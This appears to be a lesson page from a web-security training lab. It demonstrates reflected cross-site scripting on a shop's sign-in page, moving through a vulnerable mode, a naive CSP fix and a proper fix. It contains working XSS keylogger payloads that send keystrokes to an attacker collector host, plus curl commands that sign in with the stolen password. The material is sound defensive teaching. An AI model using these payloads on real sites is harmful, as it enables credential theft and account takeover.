---
id: xss-keylogger
category: A03
vulnerability: Cross-site scripting
title: A sign-in link that records the password
target: shop
entry: login
modes: vulnerable, naive, fixed
order: 140
cwe: CWE-79
severity: 3
severity_reason: Records one victim's password as they type it
guide-1-field: customer
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
source: shop/src/variants/xss-keylogger
---

## What

When a session times out, Nordvik's shop sends the customer back to the sign-in page with a notice in
the address: `login?msg=Your session has expired. Please sign in again.` The page prints `msg` above the
form, exactly as the link says.

So whoever writes the link writes part of the sign-in page. The attacker emails Erik, a customer, a link
to the real shop's real sign-in page. Its notice reads as usual, and after the text it loads a
**keylogger** from the attacker's server. Erik signs in as he always does, and every key he presses goes
to the attacker: his username and his password. This is reflected cross-site scripting used to
**steal credentials**, on the one page where people type them.

## Demo

Erik is played by the **victim bot**: a headless browser in the lab that opens the link, then types his
username and password key by key and presses Enter, as a person does. You can also play Erik yourself in
the Victim pane: open the link, then sign in as

```victim
erik.lund
```

with the password `lingonberry-2021`. Type them; the keylogger records key presses, not pasted text.

**1. Vulnerable.** This is the link the attacker emails. The notice is the real one, and the
`<script>` after it loads `k.js` from the attacker's collector, `{{collector}}`:

```victim-link
login?msg=Your session has expired. Please sign in again.<script src=//{{collector}}/k.js></script>
```

The page looks exactly like the shop's sign-in page with its usual notice. Now Erik follows the link and
signs in (a bot path is one word, so its spaces are written `%20`):

```victim-bot
erik-follows-link login?msg=Your%20session%20has%20expired.%20Please%20sign%20in%20again.<script%20src=//{{collector}}/k.js></script>
```

Erik is on his account page, and nothing looked wrong. The collector logged `GET /k.js`, then what the
keylogger sent when the form was submitted: the page, and every key Erik pressed:

```attacker-terminal
grep 'POST /k' ~/collector.log | tail -1
```

The last two words are the username and the password (Tab and Enter became spaces). Take them:

```attacker-terminal
set -- $(grep 'POST /k' ~/collector.log | tail -1 | awk '{print $(NF-1), $NF}'); echo "customer=$1 secret=$2"
```

And sign in as Erik. The shop sends you to his account:

```attacker-terminal
curl -s -c ~/shop.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://shop:3000/v/xss-keylogger/vulnerable/login --data-urlencode "customer=$1" --data-urlencode "secret=$2"
```

```attacker-terminal
curl -s -b ~/shop.jar http://shop:3000/v/xss-keylogger/vulnerable/account | grep -o 'Welcome back, [^<]*'
```

`Welcome back, erik.lund`. Unlike a stolen session, a password keeps working after Erik signs out, and
on every other site where he uses it.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The naive fix adds a Content-Security-Policy:
`script-src 'self' 'unsafe-inline'`. Have Erik follow the same link:

```victim-bot
erik-follows-link login?msg=Your%20session%20has%20expired.%20Please%20sign%20in%20again.<script%20src=//{{collector}}/k.js></script>
```

The trace shows `blocked by CSP: Loading the script 'http://{{collector}}/k.js' violates…`, and the
collector got nothing: `k.js` is on another origin, and the policy allows scripts only from the shop.
But the notice is still printed raw, and `'unsafe-inline'` allows every inline script and event
handler. So the attacker writes the keylogger into the link itself, as an `onerror` handler (with
`window.`: inside a handler, a bare `addEventListener` is the image's own). The `%20`s in this link,
including the one inside `'%20'`, are spaces once the shop decodes the link:

```victim-bot
erik-follows-link login?msg=Your%20session%20has%20expired.%20Please%20sign%20in%20again.<img%20src=x%20onerror="let%20b='';window.addEventListener('keydown',e=>{b=b.concat(e.key.length>1?'%20':e.key)},true);window.addEventListener('submit',()=>navigator.sendBeacon('//{{collector}}/k',b),true)">
```

```attacker-terminal
grep 'POST /k' ~/collector.log | tail -1
```

`POST /k erik.lund lingonberry-2021`: the same password, with no script file. The policy has no
`connect-src`, so `sendBeacon` may send it anywhere.

**3. Fixed.** Switch to *Fixed* (press `3`) and press Run on both of Erik's links again. The sign-in
page shows no notice at all, Erik signs in, and nothing reaches the collector. Open
`login?msg=expired` in the Victim pane: that is the link the fixed shop sends, and it shows the real
notice.

## Why

`vulnerable.ts` turns the link's text into markup:

```ts
return msg ? new Safe(msg) : undefined;
```

- `new Safe(msg)` says "this is already HTML". `msg` is whatever the link says, and anyone can write a
  link. The shop's own redirect only ever sends one sentence, but the page accepts any.
- The page is the sign-in form. A script there sees every key pressed in it, before the form is sent and
  before HTTPS or password hashing play any part.
- The naive mode keeps that line and sends `script-src 'self' 'unsafe-inline'`. That blocks
  `<script src>` from another origin, and nothing else: `'unsafe-inline'` allows every inline
  `<script>` and every `onerror`, `onload` and other handler attribute, which is where injected markup
  puts its code.

## Fix

`fixed.ts` never shows text from the link. The link carries a code, and the page writes only messages it
knows, encoded:

```ts
const NOTICES: Record<string, string> = { expired: "Your session has expired. Please sign in again." };
export const fixed: ModeFactory = (deps) =>
  keyloggerRouter(
    deps,
    (req) => {
      const msg = msgOf(req);
      return msg !== undefined && Object.hasOwn(NOTICES, msg) ? html`${NOTICES[msg]}` : undefined;
    },
    strictCsp(presenterOrigin),
  );
```

- **Show messages by code, never echo text.** `login?msg=expired` picks a sentence the shop wrote; any
  other `msg` shows nothing. `Object.hasOwn` keeps `msg=constructor` from finding something on the
  object's prototype. Where a value from a request must be shown, encode it (`` html`${…}` ``).
- **A CSP with `'unsafe-inline'` stops only `<script src>`.** Injected markup brings its own inline
  code, so that policy protects nothing an attacker needs.
- **The real CSP is `script-src 'self'`** (or nonces or hashes, when a page needs inline script), with
  `connect-src 'self'` so a script cannot send data away. `strictCsp` sends both.
- **The CSP is a layer, not the fix.** It limits what an injected script can do; the fix is that
  nothing gets injected.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Any text a page prints from its address is the link writer's text. On a sign-in page, that is a
  keylogger in front of the password field.
- A stolen password is worse than a stolen session: it outlives sign-out and is often reused elsewhere.
- Show fixed messages by code instead of echoing them, and encode every value you do show.
- `'unsafe-inline'` turns a Content-Security-Policy off for injected markup. Use `script-src 'self'` or
  nonces, and treat the policy as defence in depth.
- Weakness: [CWE-79: Improper Neutralization of Input During Web Page Generation](https://cwe.mitre.org/data/definitions/79.html).
- Further reading: the [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html).
